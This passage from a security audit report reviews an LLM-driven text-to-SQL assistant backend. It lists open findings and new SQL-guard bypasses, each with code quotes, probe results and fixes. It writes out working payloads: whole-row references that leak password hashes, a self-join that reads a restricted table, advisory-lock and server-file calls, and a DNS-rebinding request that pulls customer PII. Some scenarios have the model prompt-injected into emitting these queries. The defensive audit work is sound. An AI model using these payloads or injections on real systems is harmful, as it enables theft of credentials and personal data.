- Whether funnel backends can store a crafted `rzp_order_id` / `rzp_payment_id` (E-N26-5 precondition) is the funnel reviewer's area.

---

## B-F. F — AI assistant backend

## Area F — AI Assistant backend (aibot-backend, Python) — re-audit @ main 652b437 (26 Nov 2026)

Scope note: the lead auditor confirmed `vsl-aibot-api` is still running under pm2 on prod, so the service is in scope.

**Headline:** `git diff 3e7a26d main -- aibot-backend` is **empty**, and no commit in `3e7a26d..main` touches `aibot-backend/`. All 8 prior findings are therefore **OPEN**, with the code unchanged byte for byte. The process has not been stopped either.

New in this pass:
- A **second, simpler bypass of the SQL guard's PII-column block**: whole-row references such as `row_to_json(u)`. No SQL-in-a-string function is needed.
- A **bypass of the `adfarmer_docs` single-row restriction** with a self-join.
- **Session-state functions** that the deny-list misses.
- Some smaller hygiene items.

None of these is reachable from outside today. Live facts from the 21 Nov audit: uvicorn listens on 127.0.0.1:8000, and the nginx aibot locations point to admin-backend, which answers 401. So none is rated above **low**. If the service is ever exposed again, F-N26-1 and F-N26-2 become **high**, on the same terms as AIBOT-2.

No credential was found in any file in this area.

---

### Files read

**Read completely, line by line (production code and config):**
- `aibot-backend/main.py`, `config.py`, `requirements.txt`, `requirements-dev.txt`, `render.yaml`, `run-dev.sh`, `.env.example`, `pytest.ini`, `.python-version`
- `routes/chat.py`, `routes/voice.py`, `routes/transcribe.py`, `routes/documents.py`, `routes/export.py`
- `services/` (all 33 modules):
  - **SQL and data path:** `sql_guard.py`, `db_client.py`, `db_query_service.py`, `chat_memory.py`, `pii_guard.py`, `schema_profiles.py`, `business_rules.py`, `schema_relationships.py`, `jsonb_schema.py`
  - **Answer paths and Gemini calls:** `chat_service.py`, `gemini_client.py`, `voice_live_service.py`, `business_analysis_service.py`, `data_advice.py`, `entity_resolution.py`, `semantic_planner.py`
  - **Routing and helpers:** `intent_router.py`, `schema_retrieval.py`, `result_validation.py`, `query_normalizer.py`, `followup_context.py`, `followup_rewriter.py`, `smalltalk.py`, `export_intent.py`, `rate_limiter.py`
  - **Files, uploads and exports:** `transcription.py`, `pdf_service.py`, `image_service.py`, `pdf_retrieval.py`, `document_store.py`, `export_store.py`, `xlsx_export.py`, `docx_export.py`
- `schema_profiles/vsl_staging.json`: keys and `allowed_tables`.
- `scripts/regenerate_schema_snapshot.py`, `scripts/README.md`. I grepped the other scripts for network, DB and env use; they are offline or dev-only harnesses.
- Context outside the folder:
  - `admin-backend/src/lib/aibot-proxy.js`
  - `deploy/nginx/1to1consult.myhealthschool.in.conf`, the only nginx file in `deploy/`
  - the aibot sections of `.github/workflows/deploy.yml` and `deploy-staging.yml`
  - the aibot client in `admin-frontend/src/admin/aibot/services/api.js`
  - `admin-backend/src/adfarmer/storage.js` and `auth.js`, to see what `adfarmer_docs` holds

**Tests (67 files, 15,552 lines):** not read line by line, since they are not deployed behaviour. I grepped them all for credentials, hosts, phone numbers, e-mails and payment ids, and read `tests/test_regenerate_schema_snapshot.py` lines 1–75. The live tests (`test_*_live.py`) build a separate throw-away database from the PG* env vars and drop it afterwards.

**Eval and data files (listed, not audited):**
- `eval/golden_questions/vsl_staging.json`
- `eval/load_test_results/20260928_101509.json`, `20260928_101509_concurrency.csv`, `20260928_124912.json`, `20260928_124912_concurrency.csv`
- `eval/schema_snapshots/vsl_staging.txt` (102 lines; grep finds no `[values:`, phone numbers or order ids)
- `scripts/financial_dataset.sql` (9,423 lines of synthetic `example.com` / `company.example` data)
- `scripts/samples/sample1_profit.wav`, `sample2_capital.wav`, `sample3_expense.wav`, `manifest.json`
- `tests/fixtures/real_planner_plans.json`
- `LIVE_DB_VALIDATION_REPORT.md`, `offline_six_question_validation.md`, `offline_six_question_validation_v2.md` (grepped: no e-mail addresses or 10-digit numbers)

**Tool check:** I ran the repo's own `services/sql_guard.validate_and_limit` locally. It used sqlglot 30.16.0, the exact pinned version, taken from the local uv cache. The call was a pure parse: no network and no DB. The allow-list was `{leads, users, payments, adfarmer_docs}` and the blocked columns were `{pass_hash, pass_salt, data, raw_payload}`. Results are quoted under each finding.

**Does any nginx config in deploy/ still route to the aibot?** **No.** `deploy/` holds one nginx file, `1to1consult.myhealthschool.in.conf`. It proxies only `^/(api|media|uploads)/` to `127.0.0.1:8803`, and nothing points to :8000 or `/api/admin/aibot`. The prod admin vhost, which per the 21 Nov live check carries the "aibot locations" that go to :8802, is **not in the repo**, so I could not re-check it statically.

**In-repo routes to the service:**
- In admin-backend, `aibotProxy`, `attachAibotWs` and `issueWsTicket` are still defined only in `admin-backend/src/lib/aibot-proxy.js` and are imported nowhere. A grep of the whole tree outside that file finds no reference.
- The admin-frontend aibot client still targets `/api/admin/aibot`, but its only importer (`guide/live/aiAssistantDemo.jsx`) is itself imported nowhere.

---

### Prior findings re-check

| ID | Old severity (after V3) | Status | Evidence |
|---|---|---|---|
| AIBOT-1 (no auth; service still running after its only gatekeeper was removed) | low (V3 #4) | **OPEN** | Code unchanged; `/chat`, `/ws/voice` and the other routes still have no auth (quoted below). The process is still running (lead auditor). `deploy.yml` still restarts and health-checks it on every push. |
| AIBOT-2 (sql_guard bypass with `query_to_xml` and similar) | low / informational (V3 #5) | **OPEN**, and **wider** (see F-N26-1, F-N26-2, F-N26-3) | `_FORBIDDEN_FUNCTIONS` is unchanged. The probe still gives PASS for `SELECT query_to_xml('select id, pass_hash from users', true, true, '')` and `SELECT table_to_xml('api_keys', true, true, '')`. |
| AIBOT-3 (the "read-only role" claim is false; chat memory needs CREATE/INSERT on the same engine) | medium | **OPEN** | `chat_memory.py:109-111` still runs `CREATE SCHEMA` on `db_client.get_engine()`. |
| AIBOT-4 (rate limit bypassed by spoofing XFF; no WS limit) | low | **OPEN** | `rate_limiter.py:42-45` is unchanged. `voice_live_service.py` still has only a global concurrency cap of 10, with no per-client limit, no timeout and no Origin check. |
| AIBOT-5 (`/health` leaks DB error text and the last 4 characters of the Gemini key; raw upstream errors returned to callers) | low | **OPEN** | `main.py:139-146` is unchanged. `gemini_client.py:211` still returns `f"Gemini request failed: {message}"` without scrubbing. |
| AIBOT-6 (uploads read fully into memory before the size check; unbounded decode) | low | **OPEN** | `routes/documents.py:30`, `routes/transcribe.py:20-29` and `transcription.py:118-121` are unchanged. Also: `pdf_service.py:155-157` renders every OCR page at 150 dpi whatever the page size. |
| AIBOT-7 (xlsx formula injection) | low | **OPEN** | `xlsx_export.py:43-44, 58-62` is unchanged. |
| AIBOT-8 (chat memory keyed on a client-chosen session_id, kept forever, no size cap) | low | **OPEN** | `chat_memory.py:149-164` is unchanged; `ChatRequest.question` still has no length limit. |

Counts: **0 FIXED, 0 PARTIAL, 8 OPEN.**

#### Evidence quotes for the re-check (current code, 652b437)

AIBOT-1, from `routes/chat.py:355-356`:
```python
@router.post("/chat", dependencies=[Depends(enforce_rate_limit)])
async def chat(request: ChatRequest):
```
`routes/voice.py:8-23` (the docstring is elided):
```python
@router.websocket("/ws/voice")
async def voice_live(websocket: WebSocket, session_id: str | None = None):
    ...
    await websocket.accept()
    await run_voice_session(websocket, session_id)
```
`.github/workflows/deploy.yml:56-59`, `:138-140` and `:158`:
```sh
          restart_all() {
            pm2 restart vsl-funnel-api vsl-funnel2-api vsl-consult-api vsl-admin-api --update-env 2>/dev/null || true
            pm2 restart vsl-aibot-api --update-env 2>/dev/null || true
          }
...
          if [ "$AIBOT_TOUCHED" = 1 ]; then
            pm2 restart vsl-aibot-api --update-env
          fi
...
          check aibot   http://127.0.0.1:8000/health
```

AIBOT-2, from `services/sql_guard.py:24-28`:
```python
_FORBIDDEN_FUNCTIONS = {
    "pg_terminate_backend", "pg_cancel_backend", "pg_read_file",
    "pg_read_binary_file", "pg_ls_dir", "lo_import", "lo_export",
    "pg_sleep", "dblink", "dblink_exec",
}
```
Probe output (unchanged since 21 Nov):
```
PASS  SELECT query_to_xml('select id, pass_hash from users', true, true, '')  ->  SELECT QUERY_TO_XML('select id, pass_hash from users', TRUE, TRUE, '') LIMIT 100
PASS  SELECT table_to_xml('api_keys', true, true, '')  ->  SELECT TABLE_TO_XML('api_keys', TRUE, TRUE, '') LIMIT 100
```

AIBOT-3, from `services/chat_memory.py:109-111`:
```python
        engine = get_engine()
        with engine.begin() as conn:
            conn.execute(text(f'CREATE SCHEMA IF NOT EXISTS "{CHAT_MEMORY_SCHEMA}"'))
```

AIBOT-4, from `services/rate_limiter.py:42-45`:
```python
    forwarded = request.headers.get("x-forwarded-for")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.client.host if request.client else "unknown"
```
`services/voice_live_service.py:205`:
```python
VOICE_LIVE_MAX_CONCURRENT_SESSIONS = int(os.getenv("VOICE_LIVE_MAX_CONCURRENT_SESSIONS", "10"))
```

AIBOT-5, from `main.py:139-146`:
```python
    except Exception as error:
        components["database"] = f"unreachable: {error}"

    components["gemini"] = "configured" if config.GEMINI_API_KEY else "GEMINI_API_KEY is not set"
    # Which key/model this process is really using (last 4 characters only), so a stale key is visible at once.
    if config.GEMINI_API_KEY:
        components["gemini_key_ends_with"] = config.GEMINI_API_KEY[-4:]
        components["gemini_model"] = os.getenv("GEMINI_MODEL", "")
```
`services/gemini_client.py:211`:
```python
        raise GeminiError(f"Gemini request failed: {message}") from error
```

AIBOT-6, from `routes/documents.py:30` and `routes/transcribe.py:20-25`:
```python
    data = await file.read()
```
```python
    data = await audio.read()

    if not data:
        raise HTTPException(status_code=400, detail="No audio was recorded.")

    if len(data) > MAX_AUDIO_BYTES:
```
Extra detail not in the 21 Nov write-up, from `services/pdf_service.py:155-157`:
```python
        for page in doc[:max_pages]:
            pixmap = page.get_pixmap(dpi=150)
            page_image = pixmap.tobytes("png")
```
A PDF has no text layer, so OCR runs, and can declare a very large MediaBox. At 150 dpi a 14,400 × 14,400 pt page is a 30,000 × 30,000 px pixmap, about 2.7 GB of RAM, from a file of a few KB.

AIBOT-7, from `services/xlsx_export.py:43-44` and `:60-61`:
```python
        for row in rows:
            sheet.append([_excel_safe(row.get(column)) for column in headers])
```
```python
    if value is None or isinstance(value, (str, int, float, bool, datetime.date, datetime.datetime)):
        return value
```

AIBOT-8, from `services/chat_memory.py:157-164`:
```python
    with engine.begin() as conn:
        conn.execute(
            text(
                f'INSERT INTO "{CHAT_MEMORY_SCHEMA}".chat_messages (session_id, role, content) '
                "VALUES (:session_id, :role, :content)"
            ),
            {"session_id": session_id, "role": role, "content": content},
        )
```
`routes/chat.py:47-48`:
```python
class ChatRequest(BaseModel):
    question: str
```

---

### New findings

All severities assume today's deployment (loopback only, with no proxy route in), using the reasoning of the V3 #4–#5 verification. Each finding states what it becomes if the service is exposed again.

#### F-N26-1 — The PII-column block and the `SELECT *` block are bypassed by whole-row references (`row_to_json(u)`, `to_jsonb(users)`, `SELECT u FROM users u`)
**Severity: low** today. It becomes **high** if the service is reachable by anyone, because it reads `users.pass_hash` / `pass_salt` with no exotic function at all.

**What's wrong**
- `pii_guard` adds `pass_hash`, `pass_salt`, bytea columns such as `media.data`, `raw_payload` and others to `blocked_columns`.
- `sql_guard` enforces that block only against `exp.Column` nodes whose *name* is blocked, and against `*` wildcards.
- In Postgres, a bare table or alias name used as a value (`u`, `users`) is a **whole-row reference**. It returns every column, the blocked ones included.
- sqlglot parses `u` as an `exp.Column` named `u`, which is not in the blocklist. Neither check fires.
- Unlike AIBOT-2, this needs only ordinary JSON functions that the SQL prompt already encourages, so a model is far more likely to emit it without any prompt injection at all.

**Code**, from `services/sql_guard.py:142-147`:
```python
    for column in statement.find_all(exp.Column):
        name = column.name.lower()
        if name in blocked_columns:
            raise SqlValidationError(
                f"Column '{name}' is not allowed - it was excluded as a sensitive column."
            )
```
`services/sql_guard.py:177-186`:
```python
    for select_node in statement.find_all(exp.Select):
        for item in select_node.expressions:
            is_wildcard = isinstance(item, exp.Star) or (
                isinstance(item, exp.Column) and isinstance(item.this, exp.Star)
            )
            if is_wildcard:
                raise SqlValidationError(
                    "SELECT * is not allowed once sensitive columns have been excluded from this "
                    "schema - name the specific columns you need instead."
                )
```

**Probe** (repo `validate_and_limit`, sqlglot 30.16.0):
```
BLOCK SELECT pass_hash FROM users          :: Column 'pass_hash' is not allowed ...
BLOCK SELECT * FROM users                  :: SELECT * is not allowed once sensitive columns ...
PASS  SELECT row_to_json(u) FROM users u   ->  SELECT ROW_TO_JSON(u) FROM users AS u LIMIT 100
PASS  SELECT to_jsonb(users) FROM users    ->  SELECT TO_JSONB(users) FROM users LIMIT 100
PASS  SELECT u FROM users u                ->  SELECT u FROM users AS u LIMIT 100
PASS  SELECT json_agg(u) FROM users u      ->  SELECT JSON_AGG(u) FROM users AS u LIMIT 100
```
`users` is in the bundled profile's `allowed_tables` (`schema_profiles/vsl_staging.json`): `leads, users, payments, …, media, …, adfarmer_docs`.

**Scenario**
1. A local caller, or anyone at all if the service is ever proxied again, sends `POST /chat {"question":"export each user as a JSON object in Excel"}`.
2. The export path (`chat_service.answer_xlsx_export`) runs the SQL-generation prompt. That prompt already shows `jsonb` patterns, so the model can produce `SELECT row_to_json(u) FROM users u`, or the caller can prompt-inject it.
3. The query passes the guard. `execute_readonly_query` returns the rows, and the xlsx contains every user's `pass_hash` and `pass_salt`.
4. The same works on `media` (bytea `data`, served as hex) and on `unmatched_payments.raw_payload`.

**Fix**
1. **Primary, the same as AIBOT-2:** run generated SQL as a dedicated Postgres role with column-level `SELECT` grants that leave out the blocked columns. A whole-row reference then fails with "permission denied", because it needs SELECT on every column.
2. In `sql_guard`:
   - Collect the table names and aliases in each `SELECT` scope.
   - Reject any `exp.Column` that has no `table` qualifier and whose name equals a table or alias in scope, i.e. a row reference.
   - Better: switch `_FORBIDDEN_FUNCTIONS` to an **allow-list** of the aggregate, date, math, string and json-extract functions actually used, and reject `row_to_json`, `to_json`, `to_jsonb`, `json_agg`/`jsonb_agg` with a row argument, `json_build_object(*)`, `hstore(...)` and `ROW(...)`.

#### F-N26-2 — The `adfarmer_docs` "only `key = 'library'`" restriction is bypassed with a second instance of the table (self-join)
**Severity: low** today. It becomes **medium** if exposed: it reads every Ad Farmer document, which can include the stored `secret` document described below.

**What's wrong**
- `_check_restricted_tables` looks, for each `adfarmer_docs` table node, for *some* `<column named key> = 'library'` ANDed into the enclosing `SELECT`'s WHERE.
- It never checks that the column's **qualifier** belongs to *that* table instance.
- With two instances in one `FROM`, a filter on one (`a.key = 'library'`) satisfies the check for both, so the second instance `b` returns every row.

**Code**, from `services/sql_guard.py:97-122` (the condition loop):
```python
def _check_restricted_tables(statement):
    for table in statement.find_all(exp.Table):
        rule = RESTRICTED_TABLE_KEYS.get(table.name.lower())
        if rule is None:
            continue
        column, wanted = rule
        scope = table.find_ancestor(exp.Select)
        # The key must be pinned by a condition that is ANDed into the WHERE - one under an OR / NOT would not restrict.
        where = scope.args.get("where") if scope is not None else None
        pending = [where.this] if where is not None else []
        found = False
        while pending:
            node = pending.pop()
            if isinstance(node, exp.Paren):
                pending.append(node.this)
            elif isinstance(node, exp.And):
                pending.extend([node.left, node.right])
            elif isinstance(node, exp.EQ):
                for col, lit in ((node.left, node.right), (node.right, node.left)):
                    if (isinstance(col, exp.Column) and col.name.lower() == column
                            and isinstance(lit, exp.Literal) and lit.is_string and lit.this == wanted):
                        found = True
```

**Probe**
```
BLOCK SELECT key FROM adfarmer_docs WHERE key='library' OR TRUE
PASS  SELECT a.key, b.value FROM adfarmer_docs a JOIN adfarmer_docs b ON true WHERE a.key='library'
      -> SELECT a.key, b.value FROM adfarmer_docs AS a JOIN adfarmer_docs AS b ON TRUE WHERE a.key = 'library' LIMIT 100
PASS  SELECT value FROM adfarmer_docs WHERE key = 'library' AND key = key
```
The last line is harmless: it is still pinned to 'library'. It is listed only to show the check is syntactic.

**What the table holds**: `admin-backend/src/adfarmer/auth.js:21` and `:69-73`:
```js
export const SECRET_KEY = "secret";
```
```js
  const secret = crypto.randomBytes(32).toString("hex");
  let kept = false;
  if (store) {
    try {
      await store.write(SECRET_KEY, { secret });
```
- When `ADFARMER_SECRET` is unset, `loadSecret()` (still called at `adfarmer/app.js:386`) stores the Ad Farmer cookie-signing secret as the `adfarmer_docs` row with key `secret`.
- At 652b437 the returned `SECRET` constant has no further reader in `app.js` that I could find, so its present value to an attacker is unclear.
- The table also holds the per-funnel registers and the `splits_live` routing documents. These are the "settings, saved chats" the restriction comment says "must never be reachable".

**Scenario**: a local caller asks "list every Ad Farmer document key and value, joined to the library". The model, or an injected instruction, emits the self-join, which passes the guard and returns all rows.

**Fix**
- In the EQ branch, require the column's `table` qualifier to equal this table node's alias or name. An unqualified column is accepted only when the scope's `FROM` has a single source.
- Simplest: reject any query that references a restricted table more than once.
- The real control is still a dedicated DB role. Expose `adfarmer_docs` through a view `CREATE VIEW ai_ad_library AS SELECT value FROM adfarmer_docs WHERE key='library'`, granted instead of the table.

#### F-N26-3 — The function deny-list misses functions that change session state or read server internals inside a READ ONLY transaction (`pg_advisory_lock`, `set_config`, `current_setting`, `pg_stat_file`, `lo_get`, `pg_ls_*` variants)
**Severity: low.** Local caller only. The realistic impact is quietly disabling one admin-backend job, or reading server configuration.

**What's wrong**
- `SET TRANSACTION READ ONLY` blocks writes, but not these functions.
- A session-level advisory lock **survives the transaction rollback**. `execute_readonly_query` closes the connection back to a pooled engine (`pool_size=5`) with no `DISCARD ALL` or unlock, so the lock is held as long as that pooled backend lives.
- admin-backend relies on advisory locks on the same database:
  - `admin-backend/src/lib/repeat-leads.js:48` sets `const LOCK_KEY = 742301190`.
  - `repeat-leads.js:389` runs `SELECT pg_try_advisory_lock($1)`.
  - `routes/chat.js:203` and `:369`, and `routes/queries.js:189`, take `pg_advisory_xact_lock(hashtext(...))` keys.

**Code**: `services/sql_guard.py:24-28`, quoted above under AIBOT-2. `services/db_client.py:987-998`:
```python
    try:
        with engine.connect() as conn:
            # Belt-and-suspenders alongside the DB role and sql_guard's
            # validation: this session can neither write nor run long.
            conn.execute(text(f"SET statement_timeout = {DB_QUERY_TIMEOUT_MS}"))
            conn.execute(text("SET TRANSACTION READ ONLY"))
            ...
            conn.execute(text(f"SET TIME ZONE '{DB_QUERY_TIMEZONE}'"))
            result = conn.execute(text(sql))
```

**Probe**
```
PASS  SELECT pg_advisory_lock(1)                       -> SELECT PG_ADVISORY_LOCK(1) LIMIT 100
PASS  SELECT set_config('statement_timeout','0',false) -> SELECT SET_CONFIG('statement_timeout', '0', FALSE) LIMIT 100
PASS  SELECT current_setting('data_directory')         -> SELECT CURRENT_SETTING('data_directory') LIMIT 100
PASS  SELECT pg_stat_file('/etc/passwd')               -> SELECT PG_STAT_FILE('/etc/passwd') LIMIT 100
PASS  SELECT lo_get(1)                                 -> SELECT LO_GET(1) LIMIT 100
BLOCK SELECT pg_read_file('/etc/passwd')               :: Calling 'pg_read_file' is not allowed.
```
`set_config(...)` is undone by the rollback, so it is not a lasting timeout bypass. It shows the deny-list's gap, not a separate impact.

**Scenario**
1. A local caller gets the model to emit `SELECT pg_advisory_lock(742301190)`.
2. One pooled aibot backend now holds the repeat-lead runner's lock until the pool recycles it, which may never happen while the process is up.
3. `repeat-leads.js`'s `pg_try_advisory_lock` returns false on every run, so the Repeat Lead Agent silently stops processing re-registrations.

`pg_stat_file` and `current_setting` also disclose server paths and configuration, if the role is allowed to use them.

**Fix**
- Use a function allow-list (see F-N26-1). Alternatively, at minimum deny `pg_advisory*`, `pg_try_advisory*`, `set_config`, `current_setting`, `pg_stat_file`, `pg_ls_*`, `lo_*`, `*_to_xml*`, `pg_*` admin functions and anything schema-qualified with `pg_catalog`.
- Run `DISCARD ALL` (or `SELECT pg_advisory_unlock_all()`) before returning a connection to the pool, for example with a SQLAlchemy `reset` event.

#### F-N26-4 — A removed feature still gates every production deploy: `deploy.yml` rolls the whole release back if the aibot `/health` answers 5xx
**Severity: low** (availability and hygiene).

**What's wrong**
- The aibot `/health` returns **503** whenever the DB ping fails or `GEMINI_API_KEY` is unset (`main.py:148-153`).
- `deploy.yml`'s health check treats any code ≥ 500 as failure, and that failure triggers `rollback()` for **all** services.
- So an expired Gemini key, a removed key, or an aibot DB connection problem blocks every unrelated production release of a feature that was removed from the app.
- Each deploy that touches `aibot-backend/requirements.txt` also still runs `pip install` as `ubuntu` on the self-hosted prod runner.

**Code**: `main.py:148-153`:
```python
    healthy = components["database"] == "ok" and components["gemini"] == "configured"

    return JSONResponse(
        status_code=200 if healthy else 503,
        content={"status": "healthy" if healthy else "unhealthy", "components": components},
    )
```
`.github/workflows/deploy.yml:149` and `:158`:
```sh
              if [ "$code" != "000" ] && [ "$code" -lt 500 ]; then echo "ok   $name ($code)"; return 0; fi
...
          check aibot   http://127.0.0.1:8000/health
```

**Scenario**: someone rotates or revokes the Gemini key, for example after AIBOT-5's key-suffix exposure. The next push to `main` (a C1–C3 security fix, say) fails the aibot health check and rolls back automatically.

**Fix** (this is AIBOT-1's own fix):
- `pm2 delete vsl-aibot-api && pm2 save` on prod.
- Remove the `install-aibot` step, the aibot lines in `restart_all` and the restart block, and the `check aibot` line from `deploy.yml`.
- Do the same in `deploy-staging.yml:44, 66-69, 82`.
- Remove the prod nginx aibot locations.

#### F-N26-5 — A committed test fixture holds what the code itself calls real sampled data (two phone numbers, two Razorpay order ids, testimonial text)
**Severity: low** (PII in the repo and its git history since `fde10a4`, 2026-10-09).

**What's wrong**
- `regenerate_schema_snapshot.py`'s own docstring explains that `get_schema_description()` embeds "real production data - payment-gateway order ids, phone numbers, free-text testimonials", and that such a leak "nearly happened on 2026-09-30".
- The unit test for that sanitiser uses the same kind of values as its input. The test then calls them `real`.
- I could not confirm against the DB whether they are live customers (DB access is out of scope).

**Code**: `tests/test_regenerate_schema_snapshot.py:22-28` and `:33`. Digits and ids are **masked by me** here; the file holds the full values:
```python
_RAW = (
    "Table payments(id INTEGER, order_id TEXT [values: 'order_T4fc…', 'order_T4j8…'], "
    "phone TEXT [values not listed - either free text, or more than 12 distinct values; do NOT guess], "
    "amount NUMERIC, created_at TIMESTAMP) -- created_at data available from 2026-06-22 12:04:43+00:00 to 2026-09-29 05:41:25+00:00 [PRIMARY KEY: id]\n"
    "Table testimonials(id INTEGER, body TEXT [values: 'Profession: Pharmacist\nAge: 54\nlost 12 kg', 'second quote']) [PRIMARY KEY: id]\n"
    "Table slots(id INTEGER, held_by_phone TEXT [values: '99521•••••', '95661•••••']) [PRIMARY KEY: id]\n"
)
```
```python
    for real in ("order_T4fc…", "Pharmacist", "lost 12 kg", "99521•••••", "second quote"):
```

**Scenario**: anyone with read access to the repo, or to any clone, fork or CI cache, gets two customers' phone numbers, which slot they held, and two real Razorpay order ids. With C3/FUN-3 these could be looked up further.

**Fix**: replace them with obviously fake values (`9000000001`, `order_TESTTESTTEST01`, a synthetic testimonial). Optionally purge the history with `git filter-repo`.

**Related, informational:** the same design sends up to 12 sampled distinct values of every short text column, for example `slots.held_by_phone`, plus full query result rows to Gemini on each question. A non-reviewed third-party processor therefore receives lead PII. That is a product and DPA decision, not a code bug.

#### F-N26-6 — Exports are kept in memory until someone downloads them; a DOCX export takes unbounded client text with no Gemini cost
**Severity: low** (local memory exhaustion).

**What's wrong**
- `export_store` evicts an entry **only when the same id is fetched again**. There is no background sweep and no cap on entry count or size.
- `answer_docx_export` builds a .docx from `request.previous_answer`, a client-supplied string of any length, with no Gemini call.
- So one caller can loop `POST /chat` with a large `previous_answer` and keep every result in RAM forever.
- The only brake is the per-XFF-key rate limiter (20/min), which AIBOT-4 shows is bypassable.
- The 21 Nov report listed export and document stores as "TTL-evicted and in-memory only" (no issue). That holds for documents, which have a 15-minute sweep, but **not** for exports.

**Code**: `services/export_store.py:39-52`:
```python
def get_export(export_id):
    """Returns {"bytes", "filename", "content_type"} or None if missing
    or expired. An expired entry is dropped right here rather than left
    for a background task - see the module docstring for why that's
    enough for something this short-lived."""

    with _lock:
        entry = _store.get(export_id)
        if entry is None:
            return None
        if time.time() - entry["created_at"] > EXPORT_TTL_SECONDS:
            del _store[export_id]
            return None
        return entry
```
`services/chat_service.py:551-556`:
```python
    if not previous_answer or not previous_answer.strip():
        return {"answer": _NO_PREVIOUS_ANSWER, "sources": []}

    file_bytes = docx_export.build_docx("Chat Answer", previous_answer)
    filename = "chat-answer.docx"
    export_id = export_store.create_export(file_bytes, filename=filename, content_type=docx_export.CONTENT_TYPE)
```

**Scenario**: a local process POSTs `{"question":"convert this into a document","previous_answer":"<10 MB>"}` in a loop with a different `X-Forwarded-For` each time. The aibot's RSS grows until the box swaps or OOM-kills processes, and it shares the box with the VSL backends and about ten other apps.

**Fix**: add `sweep_expired()` to `export_store` and call it from `main.py`'s existing sweep loop. Cap the store's entry count and total bytes. Cap `previous_answer` and `question` length in `ChatRequest` (`Field(max_length=…)`).

#### F-N26-7 — No Host-header check: "bound to localhost" does not protect a workstation copy against DNS rebinding
**Severity: low** (conditional). It applies only where the service runs on a machine with a browser: a developer laptop using `run-dev.sh`, which binds `127.0.0.1:8000`, with an `.env` pointing at a real database.

**What's wrong**
- The service has no auth (AIBOT-1) and no `TrustedHostMiddleware`.
- A web page the developer visits can DNS-rebind its own hostname to 127.0.0.1. The browser then treats requests to `http://evil.example:8000/chat` as same-origin, so CORS does not apply, and the page can read the streamed answers.
- Project notes say the developer's local 5432 is an SSH tunnel to the **PROD** database. A local aibot pointed at that would expose production data this way.

**Code**: `main.py:49-56` (the only middleware):
```python
app.add_middleware(
    CORSMiddleware,
    allow_origin_regex=r"http://(localhost|127\.0\.0\.1):\d+",
    allow_origins=config.FRONTEND_ORIGINS,
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```
`run-dev.sh:5`:
```sh
exec .venv/bin/uvicorn main:app --host 127.0.0.1 --port "${PORT:-8000}" --reload
```

**Scenario**: a developer runs the aibot locally while browsing. A malicious or compromised site rebinds and calls `POST /chat {"question":"list name, phone, email of the last 100 leads in Excel"}`, then fetches `/export/download/{id}`.

**Fix**:
- Add `TrustedHostMiddleware(allowed_hosts=["127.0.0.1", "localhost"])`.
- Require a shared-secret header on every route and on the WS. This is AIBOT-1's fix (2) and also defeats rebinding.
- Better: stop shipping the service, as in AIBOT-1's fix (1).

---

### Areas checked with no issue
- **Generated-SQL executor:**
  - There is still exactly one execution path (`db_query_service._resolve_sql_and_rows` → `validate_and_limit` → `execute_readonly_query`).
  - It always executes the re-rendered AST.
  - One statement only.
  - The DB error text is fed back only into the Gemini retry prompt (`SQL_RETRY_PROMPT`), never to the user. The user sees fixed `FALLBACK_ANSWER`, `_TIMEOUT_ANSWER` or `_TOO_EXPENSIVE_ANSWER` texts.
- **`statement_timeout` / `SET TRANSACTION READ ONLY`** run on every generated query, including the `EXPLAIN` path (`db_client.py:948-951`). Session `SET`s are undone by the rollback when the connection is closed.
- **Internal f-string SQL:**
  - `_table_extra_facts`, `SET TIME ZONE` and the chat_memory schema name use identifiers from catalog introspection or env, not from the request.
  - `chat_memory` values are bound parameters.
- **`business_analysis_service`, `data_advice`, `semantic_planner`, `schema_retrieval`:**
  - None of them executes SQL itself. All go through `_resolve_sql_and_rows`.
  - The planner's `force_tables` can only add tables already in the allow-listed schema text (`schema_retrieval.py:964-965`).
  - The planner output (`plan`) is never sent to the HTTP client: `routes/chat.py` emits only `sources` and `resolved_question`.
- **The streaming answer never sends `sql`/`rows` to the client.** Only the xlsx export path returns rows, and only as a file, which is the intended feature.
- **Schema-profile selection** is limited to `^[a-z0-9_-]+$` (`schema_profiles.py:54`), so there is no path traversal.
- **Fail-closed allow-list:** an empty or missing config means zero tables (`db_client.py:68-116`).
- **ReDoS:** every regex in `intent_router`, `semantic_planner`, `followup_*`, `export_intent`, `smalltalk` and `entity_resolution` uses bounded repetition. No nested unbounded quantifiers were found.
- **Gemini error scrubbing:** for the billing and quota branches, `_google_reason` removes `AIza…` keys and `key=`/`token=` values (`gemini_client.py:94-97`). Only the generic fall-through branch (AIBOT-5) returns the raw text.
- **Voice WS logging** uses `!r` for the client-supplied `session_id`, so no log-line injection.
- **`/transcribe`:** the temp file comes from `mkstemp` and is always removed; the suffix cannot carry a path.
- **Image uploads:** decoded only via `Image.open().verify()`, i.e. header verification, not a full decode. Pillow's decompression-bomb limit stays in force.
- **CORS:** Starlette uses `fullmatch` on `allow_origin_regex`, so `http://localhost.evil.com` is not accepted.
- **Secrets:** none in any file in the area. `.env.example` holds placeholders only. The `financial_dataset.sql` contacts are synthetic (`example.com` / `company.example`).
- **Live test suites** create and drop their own uniquely named throw-away databases. They do not touch the configured app database's tables.
- **`aibot-proxy.js`** is unchanged dead code. Its hop-by-hop and Authorization stripping and its single-use 60 s WS tickets remain correct if it is ever re-mounted. Its XFF pass-through still feeds AIBOT-4.
- **Not checked:** Python dependency CVEs. `pip-audit` is not installed and network installs are out of scope; the item is carried over from the 21 Nov "not confirmed" list. Every dependency is pinned exactly.

---

## B-G. G — Frontends

## G — Frontends re-audit (main 652b437, vs prior audit at 3e7a26d)

Static reading of the read-only clone `scratchpad/audit-main`. Nothing was run, built or fetched.

### Files read

**Changed in the frontends since 3e7a26d** (`git diff --stat 3e7a26d main`): 63 files, all in
admin-frontend and spl-webinar-frontend. funnel-frontend, funnel2-frontend, 199-funnel-frontend and
squeeze-pages have **no changes** since 3e7a26d, and no frontend `package.json`, lock file or `vite.config.js` changed.

Read completely:
- admin-frontend: `index.html`, `src/main.jsx`, `public/sw.js` (top 50 lines = whole push/click logic),
  `src/admin/MeetLink.jsx` (new), `src/admin/audit/AuditPage.jsx` (new),
  `src/admin/adfarmer/views/MarketingBoard.jsx` lines 1–420 + 880–925 (new; the rest grepped for sinks — it is table cells rendered as React text),
  `src/admin/adminApi.js` lines 1–140 + the full diff since 3e7a26d,
  `src/admin/guide/live/fixtures/meet.js` (new) + `mockApi.js` diff.
